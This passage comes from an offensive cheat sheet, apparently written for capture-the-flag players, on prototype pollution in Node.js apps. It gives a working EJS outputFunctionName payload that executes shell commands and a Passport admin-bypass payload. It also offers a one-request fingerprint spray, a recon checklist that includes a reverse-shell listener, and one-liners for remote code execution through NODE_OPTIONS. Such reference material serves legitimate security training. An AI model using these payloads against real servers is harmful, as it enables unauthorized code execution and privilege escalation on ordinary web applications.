{"__proto__":{"outputFunctionName":"a;return global.process.mainModule.require('child_process').execSync('id').toString();var b"}}
```

Then:

```http
GET /any-render-endpoint HTTP/1.1
Host: target.com
```

→ response body contains `uid=...`.

### 16.20 Auth bypass via Passport context

```json
{"__proto__":{"user":{"id":1,"role":"admin","email":"atk@x.com"}}}
```

If subsequent middleware reads `req.user.role` and `req.user` is `{}` → reads inherited.

---

## 17. Pre-attack recon checklist

1. **Confirm Node.js** via headers, cookies, error format, response shape.
2. **Identify JSON merge surfaces** — config endpoint, profile update, settings, bulk-import, GraphQL input.
3. **Run §2.1 4-channel probes** at every endpoint. Verify with §2.2 oracle.
4. **Get source** if possible — npm package list reveals vulnerable libs (lodash <4.17.21, jQuery <3.4, etc.).
5. **Identify template engine** — `view engine` config in Express; bundle file names; error messages.
6. **Identify other sinks** — `child_process`, `axios`, `jwt`, `mongoose`, custom merges.
7. **Test cluster-stickiness** — does pollution carry across multiple sequential requests?
8. **Set up reverse-shell listener** if going for RCE.
9. **Try filter-bypass variants** in parallel.
10. **For client-side**: open DOM Invader, hit every `#hash`/`?query`-driven page.

---

## 18. One-request fingerprint spray

A single POST that probes everything:

```json
{
  "__proto__":{
    "polluted":"DETECT-TOKEN",
    "isAdmin":true,
    "outputFunctionName":"DETECT_EJS",
    "compileDebug":true,
    "head":"DETECT_PUG",
    "shell":"/bin/nope",
    "algorithms":["none"]
  },
  "constructor":{"prototype":{"polluted2":"DETECT-CTOR"}}
}
```

Then probe:

- `GET /api/anything` → look for `polluted` in response.
- `GET /admin` → look for unauthorized 200.
- `GET /any-render-page` → look for `DETECT_EJS`/`DETECT_PUG` traces (or 500 errors).
- Check server logs (if visible) for `/bin/nope` spawn errors.

Each hit narrows the gadget.

---

## 19. Common gotchas & one-liners

- **JSON.parse does NOT pollute by itself** in modern Node. The bug is in the merge that follows. Don't get distracted testing JSON.parse — test the *next step*.
- **`Object.create(null)`** has no proto. Polluting won't reach it. CTF defense may use this for one specific object; other objects still polluted.
- **`Object.freeze(Object.prototype)`** is a hard stop. If they did it, you cannot pollute. Pivot.
- **`__proto__` is a setter, not a key** on most parsers. But in JSON it's parsed as a literal key. The distinction matters when reading source.
- **Cluster workers**: pollute and exploit must hit same worker. Use keep-alive. If load-balanced, repeat-until-sticky.
- **`hasOwnProperty(src, '__proto__')`** returns `true` for JSON-parsed objects in modern Node. The naive defense (`if (k === '__proto__') continue`) is the right one; `hasOwn` check is NOT.
- The **`outputFunctionName` EJS gadget** is the most reliable Node RCE in CTF. Memorize it.
- For Pug, `compileDebug:true` is required to unlock `line`/`filename`/`head` gadgets.
- Once polluted, **every** object inherits — including ones in libraries you didn't know existed. The gadget may fire in an unexpected place.
- **Pollution may break the app** (overriding `toString`, `length`, etc.) — test gentle pollution first (`polluted`) before aggressive (`toString`).
- **Re-poll** after exploit — server-side pollution sometimes auto-reset on next response cycle in newer frameworks.
- For client-side, use `#hash` not `?query` when possible — URLSearchParams isn't sent to server (helpful for privacy / stealth).
- **DOM Invader** is the fastest way to find client-side gadgets without source.
- For RCE chains, drop a `/tmp/r.js` first via any LFI/SSRF/file-write, then point `NODE_OPTIONS` at it.
- `process.mainModule.require` works in older Node versions; `require` directly works in `vm`-escaped contexts.
- Many libraries fixed PP by *only* checking `__proto__` and forgetting `constructor.prototype`. Always try both.
- `body-parser` JSON does NOT use a recursive merge — the parse alone won't pollute. But the *application code* that consumes the parsed body often does.
- `qs` library deep-parsing of querystring (`?a[b]=c`) is enabled in Express by default (`extended: true`).
- For deeply-nested filters, the polluted gadget may need to be in the OUTER object, not nested.
- For multi-stage exploits (pollute → wait → trigger), the CTF infra may have a 30s/60s polling job. Inject, wait, watch.

---

## 20. Sources / further reading (keep offline)

- **Olivier Arteau, "Prototype Pollution Attacks in NodeJS Applications"** (NorthSec 2018) — foundational paper.
- **PortSwigger Web Security Academy — Prototype Pollution** (8 labs).
- **PortSwigger Top 10 Web Hacking Techniques** — PP appears yearly (2019–2024).
- **HackTricks /pentesting-web/deserialization/nodejs-proto-prototype-pollution**.
- **PayloadsAllTheThings/Prototype Pollution**.
- **GitHub Security Lab — multiple PP CVE writeups**.
- **Snyk research blog** — PP in popular npm packages.
- **Mickael "MaxSec" / Sergey Bobrov / s1r1us** — disclosed bug bounty reports for PP.
- **DOM Invader docs** (PortSwigger).
- **NodeJS issue tracker** — `__proto__` JSON.parse history.
- **prototype-pollution-nsec18** GitHub (Olivier Arteau).
- **server-side-prototype-pollution** Burp extension docs.
- **EJS source** — read `Template.compile()` to understand outputFunctionName gadget.
- **Pug source** — read compiler to understand compileDebug/head gadgets.
- **Handlebars source** — for parse-AST gadget.
- **HackTheBox archives** — search "prototype pollution", "NODE_OPTIONS", "EJS RCE".
- **DiceCTF / SekaiCTF / Real-World CTF** writeups featuring PP chains.
- **Asset Note research** — PP bug bounty discoveries.
- **lodash CVE list** — `CVE-2018-3721`, `CVE-2019-10744`, `CVE-2020-8203`, `CVE-2021-23337`.

---

**Print this. Drill the §2.1 4-channel detection + §14 decision tree until you can pollute + identify a gadget in <3 min. Hard PP CTF = the same EJS/Pug/child_process gadget you already know, behind one more `__proto__`-stripping sanitizer. The `outputFunctionName` EJS gadget is your default RCE — try it first.**
